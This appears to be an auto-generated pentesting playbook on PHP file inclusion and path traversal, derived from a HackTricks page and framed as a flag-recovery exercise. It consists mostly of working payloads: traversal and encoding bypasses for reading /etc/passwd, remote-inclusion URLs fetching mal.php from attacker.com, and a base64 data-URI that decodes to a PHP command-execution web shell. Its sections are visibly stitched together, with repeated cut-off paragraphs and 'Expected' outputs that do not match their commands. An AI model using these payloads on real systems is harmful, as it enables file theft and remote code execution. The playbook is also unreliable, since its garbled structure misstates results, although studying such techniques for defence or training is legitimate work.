# File Inclusion/Path traversal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-13E4389E185FE1A1`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/file-inclusion/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

Remote File Inclusion (RFI): The file is loaded from a remote server (Best: You can write the code and the server will execute it). In php this is disabled by default (allow\_url\_include).\ Local File Inclusion (LFI): The sever loads a local file. The vulnerability occurs when the user can control in some way the file that is going to be load by the server. Vulnerable PHP functions: require, require\_once, include, include\_once A interesting tool to exploit this vulnerability: https://github.com/kurobeats/fimap

## Concept

Remote File Inclusion (RFI): The file is loaded from a remote server (Best: You can write the code and the server will execute it). In php this is disabled by default (allow\_url\_include).\ Local File Inclusion (LFI): The sever loads a local file. The vulnerability occurs when the user can control in some way the file that is going to be load by the server. Vulnerable PHP functions: require, require\_once, include, include\_once A interesting tool to exploit this vulnerability: https://github.com/kurobeats/fimap

## Objective

Reproduce the documented solution for File Inclusion/Path traversal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic LFI and bypasses
- Null byte (%00)
- Encoding
- From existent folder

## Tools

curl, python, strings, file

## Phases

### exploitation: Basic LFI and bypasses

All the examples are for Local File Inclusion but could be applied to Remote File Inclusion also (page=http://myserver.com/phpshellcode.txt\\/).

Documented artifact:
http://example.com/index.php?page=../../../etc/passwd

### analysis: **Null byte (%00)**

Bypass the append more chars at the end of the provided string (bypass of: $\_GET\['param']."php") This is solved since PHP 5.4

Documented artifact:
http://example.com/index.php?page=../../../etc/passwd%00

### analysis: **Encoding**

You could use non-standard encondings like double URL encode (and others):

Documented artifact:
http://example.com/index.php?page=..%252f..%252f..%252fetc%252fpasswd
http://example.com/index.php?page=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
http://example.com/index.php?page=%252e%252e%252fetc%252fpasswd
http://example.com/index.php?page=%252e%252e%252fetc%252fpasswd%00

### analysis: From existent folder

Maybe the back-end is checking the folder path:

```python
http://example.com/index.php?page=utils/scripts/../../../../../etc/passwd
```

### analysis: Exploring File System Directories on a Server

The file system of a server can be explored recursively to identify directories, not just files, by employing certain techniques. This process involves determining the directory depth and probing for the existence of specific folders. Below is a detailed method to achieve this: 1. Determine Directory Depth: Ascertain the depth of your current directory by successfully fetching the /etc/passwd file (applicable if the server is Linux-based). An example URL might be structured as follows, indicatin

```bash
http://example.com/index.php?page=../../../etc/passwd # depth of 3
```

**Expected:** Output: The folder private likely does not exist at the specified location.

### analysis: Exploring File System Directories on a Server (command 2)

The file system of a server can be explored recursively to identify directories, not just files, by employing certain techniques. This process involves determining the directory depth and probing for the existence of specific folders. Below is a detailed method to achieve this: 1. Determine Directory Depth: Ascertain the depth of your current directory by successfully fetching the /etc/passwd file (applicable if the server is Linux-based). An example URL might be structured as follows, indicatin

```bash
http://example.com/index.php?page=private/../../../../etc/passwd # depth of 3+1=4
```

**Expected:** Output: The folder private likely does not exist at the specified location.

### analysis: Exploring File System Directories on a Server (command 3)

The file system of a server can be explored recursively to identify directories, not just files, by employing certain techniques. This process involves determining the directory depth and probing for the existence of specific folders. Below is a detailed method to achieve this: 1. Determine Directory Depth: Ascertain the depth of your current directory by successfully fetching the /etc/passwd file (applicable if the server is Linux-based). An example URL might be structured as follows, indicatin

```bash
http://example.com/index.php?page=../../../var/www/private/../../../etc/passwd
```

**Expected:** Output: The folder private likely does not exist at the specified location.

### analysis: **Path Truncation Technique**

Path truncation is a method employed to manipulate file paths in web applications. It's often used to access restricted files by bypassing certain security measures that append additional characters to the end of file paths. The goal is to craft a file path that, once altered by the security measure, still points to the desired file. In PHP, various representations of a file path can be considered equivalent due to the nature of the file system. For instance: /etc/passwd, /etc//passwd, /etc/./pa

Documented artifact:
http://example.com/index.php?page=a/../../../../../../../../../etc/passwd......[ADD MORE]....
http://example.com/index.php?page=a/../../../../../../../../../etc/passwd/././.[ADD MORE]/././.

### analysis: **Path Truncation Technique** (command 2)

Path truncation is a method employed to manipulate file paths in web applications. It's often used to access restricted files by bypassing certain security measures that append additional characters to the end of file paths. The goal is to craft a file path that, once altered by the security measure, still points to the desired file. In PHP, various representations of a file path can be considered equivalent due to the nature of the file system. For instance: /etc/passwd, /etc//passwd, /etc/./pa

Documented artifact:
http://example.com/index.php?page=a/./.[ADD MORE]/etc/passwd
http://example.com/index.php?page=a/../../../../[ADD MORE]../../../../../etc/passwd

### analysis: Remote File Inclusion

In php this is disable by default because allow_url_include is Off. It must be On for it to work, and in that case you could include a PHP file from your server and get RCE: If for some reason allow_url_include is On, but PHP is filtering access to external webpages, according to this post, you could use for example the data protocol with base64 to decode a b64 PHP code and egt RCE: {% code overflow="wrap" %} {% hint style="info" %} In the previous code, the final +.txt was added because the att

```python
http://example.com/index.php?page=http://atacker.com/mal.php
http://example.com/index.php?page=\\attacker.com\shared\mal.php
```

**Expected:** data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+txt

### analysis: Remote File Inclusion (command 2)

In php this is disable by default because allow_url_include is Off. It must be On for it to work, and in that case you could include a PHP file from your server and get RCE: If for some reason allow_url_include is On, but PHP is filtering access to external webpages, according to this post, you could use for example the data protocol with base64 to decode a b64 PHP code and egt RCE: {% code overflow="wrap" %} {% hint style="info" %} In the previous code, the final +.txt was added because the att

Documented artifact:
PHP://filter/convert.base64-decode/resource=data://plain/text,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+.txt

**Expected:** data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+txt

### analysis: Python Root element

In python in a code like this one: If the user passes an absolute path to file_name, the previous path is just removed: It is the intended behaviour according to the docs: If a component is an absolute path, all previous components are thrown away and joining continues from the absolute path component.

```python
# file_name is controlled by a user
os.path.join(os.getcwd(), "public", file_name)
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/file-inclusion/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
